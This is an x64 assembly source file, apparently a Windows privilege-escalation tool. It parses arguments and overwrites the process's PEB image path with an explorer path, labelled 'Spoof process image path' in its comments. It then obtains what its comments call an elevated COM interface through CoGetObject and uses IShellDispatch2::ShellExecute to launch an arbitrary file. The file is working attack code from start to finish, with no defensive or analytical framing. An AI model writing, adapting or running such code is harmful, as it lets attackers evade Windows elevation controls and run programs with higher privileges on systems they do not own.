option casemap:none

extern CoInitialize:proc
extern CoUninitialize:proc
extern IIDFromString:proc
extern CoGetObject:proc
extern ExitProcess:proc

.code

; Extracts the next whitespace-delimited token from [rsi..rdi),
; handling quoted substrings. Null-terminates the delimiter in place,
; strips outer quotes, and returns the cleaned pointer in rax.
; On return rsi points past any trailing whitespace.
next_arg proc
    mov     rax, rsi
    xor     edx, edx
@@l: cmp    rsi, rdi
    jge     @@s
    movzx   ecx, word ptr [rsi]
    add     rsi, 2
    cmp     cx, '"'
    je      @@q
    test    edx, edx
    jnz     @@l
    cmp     cx, '!'
    jae     @@l
    mov     word ptr [rsi-2], 0
@@w: cmp    rsi, rdi
    jge     @@s
    cmp     word ptr [rsi], '!'
    jae     @@s
    add     rsi, 2
    jmp     @@w
@@q: xor    edx, 1
    jmp     @@l
@@s: cmp    word ptr [rax], '"'
    jne     @@r
    mov     rcx, rax
@@f: add    rcx, 2
    cmp     word ptr [rcx], 0
    je      @@r
    cmp     word ptr [rcx], '"'
    jne     @@f
    add     rax, 2
    mov     word ptr [rcx], 0
@@r: ret
next_arg endp

; Parses six positional arguments from the process command line:
;   argv[0] moniker        argv[3] lpFile
;   argv[1] IID string     argv[4] lpDirectory  (optional)
;   argv[2] explorerPath   argv[5] lpParameters (optional, raw tail)
;
; Overwrites the PEB ImagePathName with explorerPath, then binds
; the moniker via CoGetObject and invokes IShellDispatch2::ShellExecute
; through the resulting interface pointer.
;
; Stack layout:
;   rsp+00h  shadow space (20h)
;   rsp+20h  callee stack args (10h)
;   rsp+30h  argv[0..5] (30h)
;   rsp+60h  IID (10h)
;   rsp+70h  BIND_OPTS3 (30h)

main proc
    sub     rsp, 0A8h
    mov     rax, gs:[60h]
    mov     rbx, [rax+20h]

    lea     rdi, [rsp+50h]
    xor     eax, eax
    mov     ecx, 10
    rep     stosq
    mov     dword ptr [rsp+70h], 30h    ; BIND_OPTS3.cbSize
    mov     dword ptr [rsp+84h], 4      ; BIND_OPTS3.dwClassContext

    mov     rsi, [rbx+78h]              ; CommandLine.Buffer
    test    rsi, rsi
    jz      @@x
    movzx   ecx, word ptr [rbx+70h]     ; CommandLine.Length
    shr     ecx, 1
    jz      @@x
    lea     rdi, [rsi+rcx*2]

    call    next_arg
    xor     r12d, r12d
@@p: cmp    rsi, rdi
    jge     @@v
    cmp     r12d, 5
    jge     @@t
    call    next_arg
    mov     [rsp+30h+r12*8], rax
    inc     r12d
    jmp     @@p
@@t: mov    [rsp+58h], rsi              ; argv[5] = unparsed remainder
@@v: cmp    r12d, 4                     ; first four args are mandatory
    jb      @@x

    ; Spoof process image path
    mov     rdi, [rbx+68h]              ; ImagePathName.Buffer
    mov     rsi, [rsp+40h]              ; argv[2] = explorerPath
@@c: lodsw
    stosw
    test    ax, ax
    jnz     @@c

    ; Initialize COM and convert the IID string
    xor     ecx, ecx
    call    CoInitialize

    mov     rcx, [rsp+38h]
    lea     rdx, [rsp+60h]
    call    IIDFromString

    ; Obtain the elevated COM interface
    mov     qword ptr [rsp+40h], 0  ; reuse consumed argv[2] slot as pUnk
    mov     rcx, [rsp+30h]          ; argv[0] = moniker display name
    lea     rdx, [rsp+70h]          ; BIND_OPTS3
    lea     r8,  [rsp+60h]          ; IID
    lea     r9,  [rsp+40h]          ; &pUnk
    call    CoGetObject
    mov     r15d, eax               ; preserve HRESULT across calls

    mov     rcx, [rsp+40h]          ; pUnk -> rcx (this pointer)
    test    rcx, rcx
    jz      @@e

    ; IShellDispatch2::ShellExecute(bstrFile, vArgs, vDir, vOp, vShow)
    mov     rax, [rcx]              ; vtable
    mov     rdx, [rsp+48h]          ; argv[3] = lpFile
    mov     r8,  [rsp+58h]          ; argv[5] = lpParameters
    mov     r9,  [rsp+50h]          ; argv[4] = lpDirectory
    mov     qword ptr [rsp+20h], 0  ; vOperation = NULL
    mov     qword ptr [rsp+28h], 5  ; vShow = SW_SHOW
    call    qword ptr [rax+48h]     ; vtable[9]
    mov     r15d, eax
    jmp     @@e

@@x: mov    r15d, 80070057h        ; E_INVALIDARG
@@e: call   CoUninitialize
    mov     ecx, r15d
    call    ExitProcess
main endp
end
